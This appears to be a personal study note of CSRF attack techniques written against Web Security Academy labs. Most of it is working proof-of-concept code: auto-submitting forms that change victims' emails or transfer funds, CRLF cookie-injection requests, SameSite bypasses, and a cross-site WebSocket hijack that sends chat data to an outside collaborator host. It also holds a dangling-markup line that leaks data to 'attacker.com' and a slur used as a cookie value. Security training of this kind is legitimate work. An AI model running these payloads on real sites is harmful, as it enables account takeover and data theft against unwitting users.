
## Conditions
- **A relevant action** `transfer fund \ change email/username`
- **Cookie-based session handling** `So the browser can send it `
- **No unpredictable request parameters** `CSRF-token`

### Old bypases 
- Remvoe it `No validate `
- Reusable `For another User`
- Request Method  `Post\get`
- Week `can be cracked`
-  Check content type (`Original:json , attacker:plan/text`)
- Check refere Headeer `Send to the website as legit.com not hacker.com`

**Example POC**
```js
<form action="URL"  method="POST">
<input type="hidden" name="{EMAIL}" value="{NEW_EMAIL}">
</form>
<script>
document.forms[0].submit();
</script>
--------------------------------------------------
<img src="https://vulnerable-website.com/email/change?email=pwned@evil-user.net">

--------------------------------------------------

fetch('https://app.example.com/my-account/change-email', {
    method: 'POST',
    credentials: 'include',
    body: 'email=hacker@evil.com&csrf=...'
});
------------------------------------------------

<!--add this to Delete the Referrer header-->

<meta name="referrer" content="never">
```

--------------------------------------------
# Bypasses 
###  token is tied to a non-session cookie
#### CRLF Or Header injection
`Reqire XSS` The site checks if they identical , not if they belong to the same user , 
- use xss to change the cookie  `Http header injection(csrfkey)` to use your `csrfkey` token
- write the exploit with your `csrf` token 

```HTTP
POST /email/change HTTP/1.1 
Host: vulnerable-website.com 
Content-Type: application/x-www-form-urlencoded 
Content-Length: 68 
Cookie: session=pSJYSScWKpmC60LpFOAHKixuFuM4uXWF; csrfKey=rZHCnSzEp8dbI6atzagGoSYyqJqTz5dv

csrf=RhV7yQDO0xcq9gLEah2WVbmuFqyOq7tY&email=wiener@normal-user.com
```
**Some apps  usess Cryptographic Derivation**

find vulnerable endpoint reflecting the response  in `Headers Section` :

![[Pasted image 20261013221358.png]]

| symbol  | meaning                               |
| ------- | ------------------------------------- |
| `%3b`   | `;`                                   |
| `%20`   | Space                                 |
| `%0d%0a | `\r`(Carriage Return)`\n` (Line Feed) |

`Note cookies can be set only with browser not burp`

```http

GET /?search=value%3b++Secure%3b+HttpOnly+%0d%0aSet-Cookie%3a+csrfKey%3dnigaaa%3b HTTP/2
Host: 0a590010038b6b5181421660000c007a.web-security-academy.net
Cookie: session=JSS3afkqwqxQsOsN66Xw5PoUigxdPZdr; csrfKey=SYpxqjfMcd6lqpg1OF9AluWzJsYzVork

-------------------------------------------response-------------------------------------------------

HTTP/2 200 OK
Set-Cookie: LastSearchTerm=value;  Secure; HttpOnly 
Set-Cookie: csrfKey=nigaaa;; Secure; HttpOnly
Content-Type: text/html; charset=utf-8
X-Frame-Options: SAMEORIGIN
Content-Length: 3574

```

 **Attention:** 
	 with CRLF injection you must specify `Path=/` to make the cookie apply to all pages `LEarn it with the hard way two times :)`
#### POC
```js
<form action="https://0ad8005c039d1a4182179c500061002f.web-security-academy.net/my-account/change-email" method="post">
<input type="hidden" name="email" value="notme@em.com">
<input type="hidden" name="csrf" value="b4mtkQKeIxUJIHtVxqBxfZO5uFZNYlrk">
<button action="submit()">
</form>
<img src="https://0ad8005c039d1a4182179c500061002f.web-security-academy.net/?search=something%3b%20Secure%3b%20HttpOnly%0d%0aSet-cookie:%20csrfKey=fYT3OH7j8SJOsLvutpS9xPGg0Vz7skpp%3b%20SameSite=None">
<script>document.forms[0].submit()</script>
```

---------------------------------------
## Bypassing SameSite

- **Strict:** Cookies are _never_ sent in cross-site requests.
- **Lax:** (Chrome's default) Cookies are _only_ sent cross-site during top-level `GET` navigations (like clicking a link).
- **None:** Cookies are _always_ sent cross-site, but must include the `Secure` attribute (HTTPS only).

###  samesite Lax  

 Bypassing Lax to send GET

```js
<script> 
document.location = 'https://vulnerable-website.com/account/transfer-payment?recipient=hacker&amount=1000000';
</script>


<script> 
document.location = 'https://.web-academy.net/my-account/change-email?_method=POST&email=moz@gmail.com' ; 
</script>
```

 Bypassing Lax to send POST

```js

https://0a0c0069044e877380db1cc1003500dc.web-security-academy.net/post/../my-account/change-email?email=one%40c.com&submit=1

<form action="https://0a0c0069044e877380db1cc1003500dc.web-security-academy.net/post/../my-account/change-email" method="GET"> 
<input type="hidden" name="email" value="one@gg.ccom"> 
<input type="hidden" name="submit" value="1"> 
</form>
<script>
document.forms[0].submit();
</script>


<form action="https://vulnerable-website.com/account/transfer-payment" method="POST"> 
<input type="hidden" name="_method" value="POST"> 
<input type="hidden" name="recipient" value="hacker"> 
<input type="hidden" name="amount" value="1000000"> 
</form>
```

Other override params and headers to try: `X-HTTP-Method-Override` header, `_method`, `method`, `X-HTTP-Method`.

-----------------------------

### Client-side redirects 
`If the endpoint accepts GET`
with `SameSite=Strict` its imposible to performe CSRF , Unless we find a redirect : )
Only `client-side redirects` .

*see our materials on DOM-based open redirection . More research* 

```js
//If found missing parameter *Encode the &*

<script>
document.location = "https://0a63000a045b548f81c957c400200028.web-security-academy.net/post/comment/confirmation?postId=../my-account/change-email?submit=1%26email=mo%40gm.com"
</script>


```

-------------------
###  SameSite restrictions via vulnerable sibling domains

### Chained with XSS
need websocket 

```
https://exploit-0ae2003d04f5b34280181183017200c4.exploit-server.net/exploit


<input type="text" value="<img src='http://attacker.com/log?data=">
<input type="hidden" name="username" > 
<input type="hidden" name="password" > 


```




### Referrer

`Note i don't remeber why i put it here and what the idea was`
```
referrer = https://mylocal/vulnerable-website.com
referrer = https://mylocal/?p=vulnerable-website.com

```


### Content type 
if the app accepts json data only
- change content type
- send this poc
```js
<form action="URL"  method="POST">
<input type="hidden" name=`{"name:"mz","email":"New@ha.com","dummy":"` value=`"}`>
</form>

<script>
document.forms[0].submit();
</script>

```



**WebSockets  CSWSH** 

## CSRF x webssocket

```html
<script>  
    var ws = new WebSocket('wss://0a4c008e04b1d678820dbf0a00c10002.web-security-academy.net/chat');  
    ws.onopen = function() {  
        ws.send("READY");  
    };  
    ws.onmessage = function(event) {  
        fetch('https://075bda6rwxdibqttav404623vu1lpbd0.oastify.com', {method: 'POST', mode: 'no-cors', body: event.data});  
    };  
</script>
```
1
